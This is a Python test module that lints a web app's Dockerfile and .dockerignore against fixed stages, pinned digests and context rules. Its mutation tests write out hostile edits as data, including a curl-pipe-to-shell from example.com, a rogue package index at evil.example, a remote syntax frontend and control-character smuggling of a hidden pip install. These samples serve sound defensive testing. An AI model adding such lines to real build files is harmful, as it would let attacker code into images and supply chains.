"""The container image of the web app has a fixed set of stages and layers.

The ``Dockerfile`` builds the image (#2447, ADR 0141). This machine builds no
image, so the image workflow in CI builds and runs it, and these tests read
the ``Dockerfile`` and the ``.dockerignore`` as text. A stage, a layer or an
instruction that the lists below do not name fails here, so the image does
not get more layers or more size by an edit that nobody reads against them.

The final stage holds seven layers, in this order: the base image, the
system packages, the Node runtime, the Python dependencies, the diagram
reader's bundle, the two Rust programs and the application code. The image
holds no ``node_modules``. A change to the code rebuilds only the last layer.
The build stages install the locked dependencies. The final stage installs
nothing and copies only the result of the build stages.
"""

import ast
import re
import sys
import tomllib
from collections.abc import Iterable
from pathlib import Path

import pytest

from evals.harness.paths import REPO_ROOT
from image_cuts import read_cuts
from katra import install_paths
from tests.factories import wheel_includes
from tests.markdown_blocks import code_blocks
from tests.source_tree import (
    NOT_THE_SERVICE,
    PYTHON,
    WHOLE_TREE,
    closure_files,
    declared_subset,
    held_files,
    import_closure,
    imports,
    matching,
    parse,
    source_files,
    workflow_paths,
)

pytestmark = pytest.mark.lint

#: The Node version of the diagram reader. The image of the ``node`` stage
#: has this version.
NODE_VERSION = (
    (REPO_ROOT / "diagram_reader" / ".node-version").read_text(encoding="utf-8").strip()
)

#: The uv version of ``uv.lock``, which CI installs too. The build stage of the
#: Python dependencies copies uv from the image of this version.
(UV_VERSION,) = (
    package["version"]
    for package in tomllib.loads((REPO_ROOT / "uv.lock").read_text(encoding="utf-8"))[
        "package"
    ]
    if package["name"] == "uv"
)

#: The one ``RUN`` of the final stage: the user of the app, and the
#: directories under its home that keep the state of the app. Each directory
#: belongs to the user. A ``RUN`` that installs a package changes this text.
_IMAGE_USER = (
    "RUN groupadd --system --gid 10001 katra"
    " && useradd --system --uid 10001 --gid katra --create-home"
    " --home-dir /home/katra --shell /usr/sbin/nologin katra"
    " && install -d -m 0700 -o katra -g katra /home/katra/.config"
    " /home/katra/.config/katra /home/katra/.local /home/katra/.local/share"
    " /home/katra/.local/share/katra"
)

#: Each stage of the ``Dockerfile`` in order: its name, the pattern of each
#: instruction that makes a layer in it, and the exact text of each other
#: instruction in it, in order. The other instructions set only the metadata
#: of the image, such as the user, the bind address and the command. The order
#: holds the metadata among themselves only: the lint does not fix the position
#: of a metadata instruction among the layers. The last stage is the image.
STAGES: tuple[tuple[str, tuple[str, ...], tuple[str, ...]], ...] = (
    (
        "node",
        (
            (
                rf"FROM node:{re.escape(NODE_VERSION)}-bookworm-slim"
                r"@sha256:[0-9a-f]{64} AS node"
            ),
            r"COPY diagram_reader/package\.json diagram_reader/package-lock\.json \./",
            r"RUN npm ci --ignore-scripts && npm cache clean --force",
            (
                r"COPY diagram_reader/build\.mjs diagram_reader/elk-stub\.mjs"
                r" diagram_reader/read\.mjs \./"
            ),
            (
                r"RUN npm run build"
                r" && npm sbom --sbom-format cyclonedx --omit dev"
                r" > dist/sbom\.cdx\.json"
            ),
        ),
        ("WORKDIR /reader",),
    ),
    (
        "rust",
        (
            r"FROM rust:[0-9.]+-slim-bookworm@sha256:[0-9a-f]{64} AS rust",
            (
                r"COPY image_decoder/Cargo\.toml image_decoder/Cargo\.lock"
                r" image_decoder/rust-toolchain\.toml \./"
            ),
            r"COPY image_decoder/\.cargo/config\.toml \.cargo/",
            r"COPY image_decoder/src/main\.rs image_decoder/src/lockdown\.rs src/",
            (
                r"RUN cargo build --release --locked --bin katra-image-decoder"
                r" && install -D -t"
                r" /out/image_decoder/target/x86_64-unknown-linux-musl/release"
                r" target/x86_64-unknown-linux-musl/release/katra-image-decoder"
            ),
            (
                r"COPY rule_engine/Cargo\.toml rule_engine/Cargo\.lock"
                r" rule_engine/rust-toolchain\.toml \./"
            ),
            r"COPY rule_engine/\.cargo/config\.toml \.cargo/",
            (
                r"COPY rule_engine/src/main\.rs rule_engine/src/allow\.rs"
                r" rule_engine/src/memory\.rs src/"
            ),
            (
                r"RUN cargo build --release --locked"
                r" --target x86_64-unknown-linux-musl"
                r" && install -D -t /out/rule_engine/target/release"
                r" target/x86_64-unknown-linux-musl/release/katra-rule-engine"
                r" && mkdir -p /out/rust_licences/rust-std"
                r' && cp -r "\$\(rustc --print sysroot\)/share/doc/rust'
                r'/COPYRIGHT-library\.html"'
                r' "\$\(rustc --print sysroot\)/share/doc/rust/licenses"'
                r" /out/rust_licences/rust-std/"
                r' && cd "\$CARGO_HOME/registry/src"'
                r" && find \. -mindepth 3 -maxdepth 3 -iname 'licen\[cs\]e\*'"
                r" -exec cp --parents \{\} /out/rust_licences/ \\;"
            ),
        ),
        ("WORKDIR /rust/image_decoder", "WORKDIR /rust/rule_engine"),
    ),
    (
        "python-deps",
        (
            r"FROM python:3\.13-slim-bookworm@sha256:[0-9a-f]{64} AS python-deps",
            (
                rf"COPY --from=ghcr\.io/astral-sh/uv:{re.escape(UV_VERSION)}"
                r"@sha256:[0-9a-f]{64}"
                r" /uv /usr/local/bin/uv"
            ),
            (
                r"COPY pyproject\.toml uv\.lock LICENSE LICENSE-CC-BY-SA-4\.0\.txt"
                r" NOTICE src/image_cuts\.py \./"
            ),
            (
                r"RUN mkdir -p src/katra config diagram_reader domains frameworks"
                r" prompts rule_engine/\.cargo rule_engine/src"
                r" && touch diagram_reader/build\.mjs diagram_reader/elk-stub\.mjs"
                r" diagram_reader/package-lock\.json diagram_reader/package\.json"
                r" diagram_reader/read\.mjs"
                r" rule_engine/\.cargo/config\.toml rule_engine/Cargo\.toml rule_engine/Cargo\.lock"
                r" rule_engine/rust-toolchain\.toml"
                r" rule_engine/src/main\.rs rule_engine/src/allow\.rs"
                r" rule_engine/src/memory\.rs"
                r" && for extra in \$KATRA_EXTRAS;"
                r' do set -- "\$@" --extra "\$extra"; done'
                r" && uv sync --frozen --no-cache --no-default-groups --group web"
                r' "\$@"'
                # The build deletes each listed path (ADR 0161).
                r" && \.venv/bin/python image_cuts\.py"
            ),
        ),
        (
            # The one build argument: the extras of the Python dependencies.
            # Only this stage declares it, so it changes no other layer.
            'ARG KATRA_EXTRAS=""',
            "ENV UV_COMPILE_BYTECODE=1 UV_LINK_MODE=copy UV_PYTHON_DOWNLOADS=never",
            "WORKDIR /app",
        ),
    ),
    (
        "image",
        (
            # The base image.
            r"FROM python:3\.13-slim-bookworm@sha256:[0-9a-f]{64}",
            # The system packages: none. The user and its directories.
            re.escape(_IMAGE_USER),
            # The Node runtime, without npm.
            r"COPY --from=node /usr/local/bin/node /usr/local/bin/node",
            # The Python dependencies.
            r"COPY --from=python-deps /app/\.venv /app/\.venv",
            # The diagram reader's bundle, its licence notices and its SBOM.
            r"COPY --from=node /reader/dist /app/diagram_reader/dist",
            # The image decoder and the rule engine, at the paths that
            # katra.images and katra.rego_rules read, and the licence files of
            # their crates.
            r"COPY --from=rust /out /app",
            # The application code.
            r"COPY \. /app",
        ),
        (
            # The app binds each address of the container and keeps the
            # default Public Origin.
            (
                "ENV PATH=/app/.venv/bin:$PATH PYTHONPATH=/app/src"
                " PYTHONDONTWRITEBYTECODE=1 PYTHONUNBUFFERED=1 KATRA_BIND=0.0.0.0"
            ),
            "WORKDIR /app",
            "USER katra",
            "EXPOSE 8000",
            # The exec form, so SIGTERM reaches the server.
            'CMD ["python", "-m", "webapp.main"]',
        ),
    ),
)

#: The instructions that make a layer.
LAYER_INSTRUCTIONS = frozenset({"FROM", "RUN", "COPY", "ADD"})

#: A parser directive, such as ``# syntax=``, which selects a BuildKit
#: frontend, or ``# escape=``, which changes how the parser reads each line.
_DIRECTIVE = re.compile(r"#\s*(?:syntax|escape|check)\s*=", re.IGNORECASE)

#: A character that is not printable ASCII and not a line end. Python reads
#: some of these characters, such as ``\r`` and ``\x1f``, as white space or as
#: a line end, and BuildKit does not. So the lint refuses each of them, and
#: reads only text on which the two agree.
_FOREIGN = re.compile(r"[^\n -~]")

#: The digest of an image reference.
_DIGEST = re.compile(r"@sha256:[0-9a-f]{64}$")

#: The text in a ``RUN`` of the final stage that names a build tool or a
#: package manager. Each ``RUN`` has its exact text in :data:`STAGES`, so this
#: rule finds no fault today that the exact text misses. It checks the text of
#: a ``RUN`` that an edit adds to :data:`STAGES`.
_BUILD_TOOL = re.compile(
    r"\b(uv|pip|pip3|npm|npx|gcc|g\+\+|make|build-essential|git)\b"
)

#: For each package manager: its name, the pattern of its command, and the
#: text that its ``RUN`` must hold after the last command, so that the layer
#: keeps no package list and no cache. The ``apt`` pattern needs a space
#: after the name, so the path ``/var/lib/apt/lists`` does not match it. Like
#: :data:`_BUILD_TOOL`, this rule checks the text of a ``RUN`` that an edit
#: adds to :data:`STAGES`.
_CLEANUP = (
    ("apt", re.compile(r"\bapt(?:-get)?\s"), "rm -rf /var/lib/apt/lists/*"),
    ("npm", re.compile(r"\bnpm (?:ci|install|i)\b"), "npm cache clean --force"),
    ("uv", re.compile(r"\buv sync\b"), "--no-cache"),
    ("pip", re.compile(r"\bpip3? install\b"), "--no-cache-dir"),
)

#: The paths that the build context may hold. Each other path, such as
#: ``.git``, ``tests``, ``evals``, ``docs`` and local state, stays out.
CONTEXT = frozenset(
    {
        "pyproject.toml",
        "uv.lock",
        "LICENSE",
        "LICENSE-CC-BY-SA-4.0.txt",
        "NOTICE",
        "config",
        "diagram_reader",
        "domains",
        "examples/orders.md",
        "frameworks",
        "image_decoder",
        "prompts",
        "rule_engine",
        "src",
        "webapp",
    }
)

#: The local state inside the paths of :data:`CONTEXT`, which the
#: ``.dockerignore`` must exclude again. The credential patterns of the
#: ``.gitignore`` come in addition, through :func:`credential_patterns`.
EXCLUDED_AGAIN = (
    "diagram_reader/node_modules",
    "diagram_reader/dist",
    "image_decoder/target",
    "rule_engine/target",
    "**/__pycache__",
)

#: The comment of the ``.gitignore`` that starts its block of credential
#: patterns. The block ends at the next blank line.
_CREDENTIALS = "# Credentials and keys"


def instructions(text: str) -> list[str]:
    """The instructions of the ``Dockerfile`` ``text``, each on one line.

    Docker removes each comment line and each blank line first, so a ``\\``
    at the end of a comment continues nothing. Then Docker removes each ``\\``
    at the end of a line, with the line end, and puts nothing in its place.
    The text holds only the characters that :data:`_FOREIGN` lets through.
    """
    code = "\n".join(
        line
        for line in text.splitlines()
        if line.strip() and not line.strip().startswith("#")
    )
    joined = re.sub(r"\\ *\n", "", code)
    return [" ".join(line.split()) for line in joined.splitlines()]


def rules(text: str) -> list[str]:
    """The rules of an ignore file ``text``: each line that is not blank and not
    a comment. An ignore file has no continuation line."""
    return [
        line.strip()
        for line in text.splitlines()
        if line.strip() and not line.startswith("#")
    ]


def stages(text: str) -> list[list[str]]:
    """The instructions of ``text``, one list for each ``FROM``."""
    found: list[list[str]] = []
    for line in instructions(text):
        if line.split()[0].upper() == "FROM":
            found.append([])
        if not found:
            raise ValueError(f"an instruction comes before the first FROM: {line}")
        found[-1].append(line)
    return found


def _foreign_faults(text: str) -> list[str]:
    """One fault for each distinct character of ``text`` that
    :data:`_FOREIGN` refuses."""
    return [
        f"a character that is not printable ASCII: {char!r}"
        for char in sorted(set(_FOREIGN.findall(text)))
    ]


def dockerfile_faults(text: str) -> list[str]:
    """Each way that ``text`` breaks the rules of the image. A character that
    :data:`_FOREIGN` refuses stops the read, so no reader sees it."""
    faults = _foreign_faults(text)
    if faults:
        return faults
    faults.extend(
        f"a parser directive: {line.strip()}"
        for line in text.splitlines()
        if _DIRECTIVE.match(line.strip())
    )
    built = stages(text)
    if len(built) != len(STAGES):
        faults.append(f"{len(built)} stages, and the list names {len(STAGES)}")
    for (name, patterns, metadata), stage in zip(STAGES, built, strict=False):
        layers = [line for line in stage if line.split()[0] in LAYER_INSTRUCTIONS]
        others = [line for line in stage if line.split()[0] not in LAYER_INSTRUCTIONS]
        if len(layers) != len(patterns):
            faults.append(
                f"stage {name}: {len(layers)} layers, and the list names"
                f" {len(patterns)}"
            )
        faults.extend(
            f"stage {name}: layer {index} is not on the list: {line}"
            for index, (pattern, line) in enumerate(
                zip(patterns, layers, strict=False), start=1
            )
            if not re.fullmatch(pattern, line)
        )
        faults.extend(
            f"stage {name}: an instruction that is not on the list: {line}"
            for line in others
            if line not in metadata
        )
        if [line for line in others if line in metadata] != list(metadata):
            faults.append(f"stage {name}: the metadata must be, in order: {metadata}")
    declared: set[str] = set()
    for stage in built:
        for line in stage:
            faults.extend(_pin_faults(line, declared))
            faults.extend(_cleanup_faults(line))
        words = stage[0].split()
        if len(words) == 4 and words[2].upper() == "AS":
            declared.add(words[3])
    if built:
        faults.extend(
            f"the image holds a build tool: {line}"
            for line in built[-1]
            if line.startswith("RUN ") and _BUILD_TOOL.search(line)
        )
    return faults


def _pin_faults(line: str, declared: set[str]) -> list[str]:
    """A base image or a copied image that ``line`` names without a digest.

    A source is a stage only when an earlier ``FROM … AS`` in ``declared``
    names it. Each other source is an image.
    """
    words = line.split()
    sources = [
        word.removeprefix("--from=") for word in words if word.startswith("--from=")
    ]
    if words[0] == "FROM":
        sources.append(words[1])
    return [
        f"an image that is not pinned by digest: {source}"
        for source in sources
        if source not in declared and not _DIGEST.search(source)
    ]


def _cleanup_faults(line: str) -> list[str]:
    """A ``RUN`` that leaves a package list or a cache in its layer."""
    if not line.startswith("RUN "):
        return []
    faults = []
    for name, command, cleanup in _CLEANUP:
        found = list(command.finditer(line))
        if found and cleanup not in line[found[-1].end() :]:
            faults.append(
                f"a RUN of {name} that does not hold {cleanup!r} after its last"
                f" command: {line}"
            )
    return faults


def credential_patterns(gitignore: str) -> list[str]:
    """The credential patterns of ``gitignore``: each rule of the block that
    starts with the comment :data:`_CREDENTIALS`."""
    _, found, rest = gitignore.partition(_CREDENTIALS)
    if not found:
        raise ValueError(f"the .gitignore has no block {_CREDENTIALS!r}")
    block = rest.split("\n\n", 1)[0].splitlines()[1:]
    return rules("\n".join(block))


def dockerignore_faults(text: str, gitignore: str) -> list[str]:
    """Each way that ``text`` lets a path into the build context that the
    image does not use, or keeps out a path that it uses.

    The rules are exactly ``*``, then one ``!`` rule for each path of
    :data:`CONTEXT`, then the exclusions of :data:`EXCLUDED_AGAIN` and of the
    credential patterns, in order. So no other exclusion keeps out a file
    that the image uses. A character that :data:`_FOREIGN` refuses stops the
    read, so no reader sees it.
    """
    faults = _foreign_faults(text + gitignore)
    if faults:
        return faults
    found = rules(text)
    if not found or found[0] != "*":
        faults.append("the first rule must exclude each path: *")
    let_in = [rule for rule in found if rule.startswith("!")]
    faults.extend(
        f"a path that the image does not use: {rule}"
        for rule in let_in
        if rule.removeprefix("!").strip("/") not in CONTEXT
    )
    named = {rule.removeprefix("!").strip("/") for rule in let_in}
    faults.extend(
        f"the context lacks a rule that lets in {path}"
        for path in sorted(CONTEXT - named)
    )
    last = max(
        (index for index, rule in enumerate(found) if rule.startswith("!")),
        default=-1,
    )
    faults.extend(
        f"an exclusion before the last ! rule: {rule}"
        for rule in found[1:last]
        if not rule.startswith("!")
    )
    after = found[last + 1 :]
    excluded = EXCLUDED_AGAIN + tuple(
        f"**/{pattern}" for pattern in credential_patterns(gitignore)
    )
    faults.extend(
        f"the context must exclude {path} after the last ! rule"
        for path in excluded
        if path not in after
    )
    faults.extend(
        f"a rule that is not on the list: {rule}"
        for rule in after
        if rule not in excluded
    )
    if not faults and after != list(excluded):
        faults.append(f"the rules after the last ! rule must be, in order: {excluded}")
    return faults


def _text(path: Path) -> str:
    """The text of ``path`` as BuildKit reads it: each ``\\r`` stays."""
    return path.read_bytes().decode("utf-8")


def _dockerfile() -> str:
    return _text(REPO_ROOT / "Dockerfile")


def _dockerignore() -> str:
    return _text(REPO_ROOT / ".dockerignore")


def _gitignore() -> str:
    return _text(REPO_ROOT / ".gitignore")


def test_a_carriage_return_in_a_file_reaches_the_lint(tmp_path, monkeypatch):
    """Python reads a ``\\r`` on disk as a line end, and BuildKit keeps it
    in the line. So each reader of the three files keeps it, and the lint
    refuses it."""
    clean = {
        "Dockerfile": _dockerfile(),
        ".dockerignore": _dockerignore(),
        ".gitignore": _gitignore(),
    }
    for name, text in clean.items():
        (tmp_path / name).write_bytes(text.replace("\n", "\r", 1).encode("utf-8"))
    monkeypatch.setattr(sys.modules[__name__], "REPO_ROOT", tmp_path)
    fault = "a character that is not printable ASCII: '\\r'"

    assert fault in dockerfile_faults(_dockerfile())
    assert fault in dockerignore_faults(_dockerignore(), clean[".gitignore"])
    assert fault in dockerignore_faults(clean[".dockerignore"], _gitignore())


def test_the_dockerfile_keeps_the_fixed_stages_and_layers():
    assert dockerfile_faults(_dockerfile()) == []


@pytest.mark.parametrize("program", ["diagram_reader", "rule_engine"])
def test_the_wheel_names_each_file_of_a_program_that_the_install_builds(program):
    """hatchling copies a named directory whole, with the files that git
    ignores, so a directory row puts ``node_modules`` or ``target`` in each build
    of a checkout. The wheel names each file that the install and the build of
    the program read. A dotfile serves git and CI alone."""
    held = {
        path.relative_to(REPO_ROOT).as_posix()
        for path in matching(f"{program}/**/*")
        if path.is_file() and not path.name.startswith(".")
    }

    rows = {
        source: target
        for source, target in wheel_includes().items()
        if source.startswith(program)
    }

    assert rows == {source: f"katra/_bundled/{source}" for source in held}


def test_the_python_stage_makes_each_path_that_the_wheel_includes():
    """hatchling stops the build at a ``force-include`` path that does not
    exist. The stage copies none of them, so a change to one installs no
    package again."""
    (run,) = [line for line in instructions(_dockerfile()) if "uv sync" in line]
    made = {
        path
        for paths in re.findall(r"(?:mkdir -p|touch) ([^&]+)", run)
        for path in paths.split()
    }

    assert not wheel_includes().keys() - made


def test_the_build_context_holds_only_what_the_image_uses():
    assert dockerignore_faults(_dockerignore(), _gitignore()) == []


def _changed(old: str, new: str) -> str:
    """The ``Dockerfile`` with its last ``old`` replaced by ``new``."""
    text = _dockerfile()
    assert old in text
    head, _, tail = text.rpartition(old)
    return head + new + tail


@pytest.mark.parametrize(
    ("old", "new", "fault"),
    [
        pytest.param(
            'CMD ["python", "-m", "webapp.main"]',
            'CMD ["python", "-m", "webapp.main"]\nFROM scratch AS extra',
            "5 stages, and the list names 4",
            id="a new stage",
        ),
        pytest.param(
            "COPY . /app",
            "RUN mkdir /app/cache\nCOPY . /app",
            "stage image: 8 layers, and the list names 7",
            id="a new layer",
        ),
        pytest.param(
            "COPY . /app",
            "COPY src /app/src\nCOPY webapp /app/webapp",
            "stage image: layer 7 is not on the list: COPY src /app/src",
            id="the code in two layers",
        ),
        pytest.param(
            "FROM python:3.13-slim-bookworm@sha256:"
            "f0fa218d5b06f9b9235024fa061cde2cb141f726de52134471053d2d9b5324a3\n",
            "FROM python:3.13-slim-bookworm\n",
            "an image that is not pinned by digest: python:3.13-slim-bookworm",
            id="a base image with no digest",
        ),
        pytest.param(
            f"FROM node:{NODE_VERSION}-",
            "FROM node:22.11.0-",
            "stage node: layer 1 is not on the list",
            id="a Node version that is not the diagram reader's",
        ),
        pytest.param(
            f"uv:{UV_VERSION}@",
            "uv:0.11.29@",
            "stage python-deps: layer 2 is not on the list",
            id="a uv version that is not the one of uv.lock",
        ),
        pytest.param(
            "--group web",
            "--group web --group dev",
            "stage python-deps: layer 4 is not on the list",
            id="the dev group",
        ),
        pytest.param(
            "RUN groupadd",
            "RUN apt-get update && apt-get install -y gcc && groupadd",
            "a RUN of apt that does not hold",
            id="a package list left in a layer",
        ),
        pytest.param(
            "RUN groupadd",
            "RUN apt-get update && apt-get install -y gcc"
            " && rm -rf /var/lib/apt/lists/* && groupadd",
            "the image holds a build tool",
            id="a build tool in the image",
        ),
        pytest.param(
            "USER katra",
            "ARG KATRA_EXTRAS\nUSER katra",
            "stage image: an instruction that is not on the list: ARG KATRA_EXTRAS",
            id="the extras in the image",
        ),
        pytest.param(
            'ARG KATRA_EXTRAS=""\n',
            "",
            "stage python-deps: the metadata must be, in order",
            id="no build argument",
        ),
        pytest.param(
            "USER katra",
            "USER root",
            "stage image: an instruction that is not on the list: USER root",
            id="the root user",
        ),
        pytest.param(
            "EXPOSE 8000",
            "EXPOSE 8000\nHEALTHCHECK CMD true",
            "an instruction that is not on the list: HEALTHCHECK CMD true",
            id="an instruction that is not on the list",
        ),
        pytest.param(
            "KATRA_BIND=0.0.0.0",
            "KATRA_BIND=127.0.0.1",
            "stage image: an instruction that is not on the list: ENV",
            id="a loopback bind",
        ),
        pytest.param(
            "KATRA_BIND=0.0.0.0",
            "KATRA_BIND=0.0.0.0 KATRA_PUBLIC_ORIGIN=https://katra.example",
            "stage image: an instruction that is not on the list: ENV",
            id="an origin in the image",
        ),
        pytest.param(
            'CMD ["python", "-m", "webapp.main"]',
            "CMD python -m webapp.main",
            "stage image: an instruction that is not on the list: CMD python",
            id="a CMD in shell form",
        ),
        pytest.param(
            "RUN groupadd",
            "RUN apt update && apt install -y curl && groupadd",
            "a RUN of apt that does not hold",
            id="apt in place of apt-get",
        ),
        pytest.param(
            "RUN groupadd",
            "RUN rm -rf /var/lib/apt/lists/* && apt-get update"
            " && apt-get install -y curl && groupadd",
            "a RUN of apt that does not hold",
            id="the cleanup before the install",
        ),
        pytest.param(
            "RUN groupadd",
            "RUN curl -fsSL https://example.com/install.sh | sh && groupadd",
            "stage image: layer 2 is not on the list",
            id="a script from the network",
        ),
        pytest.param(
            "RUN mkdir -p src/katra config diagram_reader domains frameworks prompts",
            "RUN mkdir -p src/katra config diagram_reader domains frameworks prompts"
            " && pip install --no-cache-dir requests",
            "stage python-deps: layer 4 is not on the list",
            id="a pip install after the mkdir",
        ),
        pytest.param(
            "COPY --from=node /reader/dist /app/diagram_reader/dist",
            "COPY --from=node /reader/node_modules /app/diagram_reader/node_modules",
            "stage image: layer 5 is not on the list",
            id="the reader's packages in the image",
        ),
        pytest.param(
            "RUN groupadd",
            "RUN npm install -g pnpm && groupadd",
            "stage image: layer 2 is not on the list",
            id="a global npm install",
        ),
        pytest.param(
            "USER katra",
            "ENV KATRA_BIND=127.0.0.1\nUSER katra",
            "stage image: an instruction that is not on the list: ENV KATRA_BIND",
            id="a later loopback bind",
        ),
        pytest.param(
            "FROM python:3.13-slim-bookworm@sha256:"
            "f0fa218d5b06f9b9235024fa061cde2cb141f726de52134471053d2d9b5324a3\n",
            "FROM debian\n",
            "an image that is not pinned by digest: debian",
            id="an image with no ':' and no '/'",
        ),
        pytest.param(
            "COPY . /app",
            "COPY --from=busybox /bin/sh /bin/sh\nCOPY . /app",
            "an image that is not pinned by digest: busybox",
            id="a copied image with no ':' and no '/'",
        ),
        pytest.param(
            "USER katra",
            "ENV KATRA_BIND 127.0.0.1\nUSER katra",
            "stage image: an instruction that is not on the list: ENV KATRA_BIND",
            id="a bind in the legacy ENV form",
        ),
        pytest.param(
            "KATRA_BIND=0.0.0.0",
            "KATRA_BIND=127.0.0.1 FOO=a\\ KATRA_BIND=0.0.0.0",
            "stage image: an instruction that is not on the list: ENV",
            id="a bind after an escaped space",
        ),
        pytest.param(
            "PYTHONPATH=/app/src",
            "PYTHONPATH=/app/src:/app/tests",
            "stage image: an instruction that is not on the list: ENV",
            id="a PYTHONPATH that names the tests",
        ),
        pytest.param(
            "USER katra",
            "USER 00",
            "stage image: an instruction that is not on the list: USER 00",
            id="the root user as 00",
        ),
        pytest.param(
            "USER katra",
            "USER 0000",
            "stage image: an instruction that is not on the list: USER 0000",
            id="the root user as 0000",
        ),
        pytest.param(
            'CMD ["python", "-m", "webapp.main"]',
            'CMD ["sh", "-c", "pip install x && python -m webapp.main"]',
            "stage image: an instruction that is not on the list: CMD",
            id="a CMD that runs pip",
        ),
        pytest.param(
            "WORKDIR /app\nCOPY pyproject",
            "ENV UV_INDEX_URL=http://evil.example/simple\nWORKDIR /app\nCOPY pyproject",
            "stage python-deps: an instruction that is not on the list: ENV UV_INDEX_URL",
            id="a package index in the build stage",
        ),
        pytest.param(
            "# The container image",
            "# syntax=example.com/evil/frontend\n# The container image",
            "a parser directive: # syntax=example.com/evil/frontend",
            id="a syntax directive",
        ),
        pytest.param(
            "# The container image",
            "# escape=`\n# The container image",
            "a parser directive: # escape=`",
            id="an escape directive",
        ),
        pytest.param(
            "# and stops it.\n",
            "# and stops it. \\\nRUN pip install pytest\n",
            "the image holds a build tool: RUN pip install pytest",
            id="a comment that ends in a backslash before a RUN",
        ),
        pytest.param(
            "# and stops it.\n",
            "# and stops it. \\\nUSER root\n",
            "an instruction that is not on the list: USER root",
            id="a comment that ends in a backslash before a USER",
        ),
        pytest.param(
            "/home/katra/.config /home/katra/.config/katra \\\n",
            "/home/katra/.config /home/katra/.config/katra \\\n"
            "\x1f#; pip install pytest; install -d \\\n",
            "a character that is not printable ASCII: '\\x1f'",
            id="a unit separator before a comment in a RUN",
        ),
        pytest.param(
            "--ignore-scripts &&",
            "--ignore-scripts\x1f &&",
            "a character that is not printable ASCII: '\\x1f'",
            id="a unit separator after an npm option",
        ),
        pytest.param(
            "/home/katra/.config /home/katra/.config/katra \\\n",
            "/home/katra/.config /home/katra/.config/katra \\\r# x\n",
            "a character that is not printable ASCII: '\\r'",
            id="a carriage return before a comment in a RUN",
        ),
        pytest.param(
            "PYTHONUNBUFFERED=1 \\\n    KATRA_BIND=0.0.0.0",
            "PYTHONUNBUFFERED=1\\\nKATRA_BIND=0.0.0.0",
            "stage image: an instruction that is not on the list: ENV",
            id="a continuation that joins two words",
        ),
    ],
)
def test_a_dockerfile_that_breaks_a_rule_fails(old, new, fault):
    faults = dockerfile_faults(_changed(old, new))

    assert any(fault in found for found in faults), faults


@pytest.mark.parametrize(
    ("old", "new", "fault"),
    [
        pytest.param("*\n", "", "the first rule must exclude each path", id="no *"),
        pytest.param(
            "!webapp/\n",
            "!webapp/\n!tests/\n",
            "a path that the image does not use: !tests/",
            id="the tests",
        ),
        pytest.param(
            "diagram_reader/node_modules\n",
            "",
            "the context must exclude diagram_reader/node_modules",
            id="local node_modules",
        ),
        pytest.param(
            "diagram_reader/dist\n",
            "",
            "the context must exclude diagram_reader/dist",
            id="a local bundle",
        ),
        pytest.param(
            "!NOTICE\n",
            "",
            "the context lacks a rule that lets in NOTICE",
            id="a context path with no rule",
        ),
        pytest.param(
            "**/*.jks\n",
            "**/*.jks\n!webapp/\n",
            "the context must exclude **/__pycache__ after the last ! rule",
            id="an exclusion before the last ! rule",
        ),
        pytest.param(
            "**/*.pem\n",
            "",
            "the context must exclude **/*.pem after the last ! rule",
            id="a credential pattern of the .gitignore",
        ),
        pytest.param(
            "**/*.jks\n",
            "**/*.jks\n**/*.md\n",
            "a rule that is not on the list: **/*.md",
            id="an exclusion of each Markdown file",
        ),
        pytest.param(
            "**/*.jks\n",
            "**/*.jks\nprompts\n",
            "a rule that is not on the list: prompts",
            id="an exclusion of the prompts",
        ),
        pytest.param(
            "**/*.jks\n",
            "**/*.jks\nsrc/katra\n",
            "a rule that is not on the list: src/katra",
            id="an exclusion of the code",
        ),
        pytest.param(
            "!src/\n",
            "!src/\nprompts\n",
            "an exclusion before the last ! rule: prompts",
            id="an exclusion between the ! rules",
        ),
        pytest.param(
            "**/*.jks\n",
            "**/*.jks\n# end \\\n!tests\n",
            "a path that the image does not use: !tests",
            id="a comment that ends in a backslash before a ! rule",
        ),
        pytest.param(
            "**/*.jks\n",
            "**/*.jks\n# end \\\n!.git\n",
            "a path that the image does not use: !.git",
            id="a comment that ends in a backslash before the git store",
        ),
        pytest.param(
            "\n*\n",
            "\n\x1f*\n",
            "a character that is not printable ASCII: '\\x1f'",
            id="a unit separator before *",
        ),
        pytest.param(
            "\n*\n",
            "\n*\x1f\n",
            "a character that is not printable ASCII: '\\x1f'",
            id="a unit separator after *",
        ),
        pytest.param(
            "\n*\n",
            "\n*\x1e\n",
            "a character that is not printable ASCII: '\\x1e'",
            id="a record separator after *",
        ),
    ],
)
def test_a_dockerignore_that_lets_in_another_path_fails(old, new, fault):
    text = _dockerignore()
    assert old in text

    faults = dockerignore_faults(text.replace(old, new, 1), _gitignore())

    assert any(fault in found for found in faults), faults


def test_the_walk_reads_each_import_shape(tmp_path):
    """Each import shape that ``tests`` code writes reaches the closure."""
    shapes = {
        "one": "import tests.two\n",
        "two": "from .three import x\n",
        "three": "from . import four\n",
        "four": "from tests import five\n",
        "five": "from tests.six import y\n",
        "six": "",
    }
    (tmp_path / "tests").mkdir()
    for name, text in shapes.items():
        (tmp_path / "tests" / f"{name}.py").write_text(text, encoding="utf-8")

    assert import_closure([tmp_path / "tests" / "one.py"], "tests", tmp_path) == {
        f"tests.{name}" for name in shapes if name != "one"
    }


def test_the_image_checks_import_a_module_of_tests():
    """Guards the closure: a walk that finds no import agrees with any filter."""
    assert closure_files(REPO_ROOT / "tests" / "image_checks.py") >= {
        "tests/__init__.py",
        "tests/image_checks.py",
        "tests/factories.py",
    }


def evals_imports(paths: Iterable[str], root: Path) -> dict[str, list[str]]:
    """Each of ``paths`` under ``root`` that imports a module of ``evals``, with
    the targets it imports."""
    reached = {
        path: sorted(
            target
            for target in imports(parse(root / path)).values()
            if target.split(".")[0] == "evals"
        )
        for path in paths
    }
    return {path: found for path, found in reached.items() if found}


def test_the_image_checks_import_no_module_of_evals():
    """The image job mounts ``tests`` into an image that holds no ``evals``
    package, so no module that ``tests/image_checks.py`` imports may import one
    of ``evals``."""
    closure = closure_files(REPO_ROOT / "tests" / "image_checks.py")

    assert not evals_imports(closure, REPO_ROOT)


def test_an_import_of_evals_is_found(tmp_path):
    """Positive check: a module that imports ``evals`` is named, and one that
    does not is not."""
    (tmp_path / "helper.py").write_text("from evals.harness.paths import REPO_ROOT\n")
    (tmp_path / "other.py").write_text("from pathlib import Path\n")

    assert evals_imports(["helper.py", "other.py"], tmp_path) == {
        "helper.py": ["evals.harness.paths.REPO_ROOT"]
    }


@pytest.mark.parametrize("event", ["push", "pull_request"])
def test_the_image_workflow_runs_on_each_path_that_the_image_uses(event):
    """The ``.dockerignore`` and the path filter of the image workflow are two
    readers of one list, so this test holds them together. The image job runs
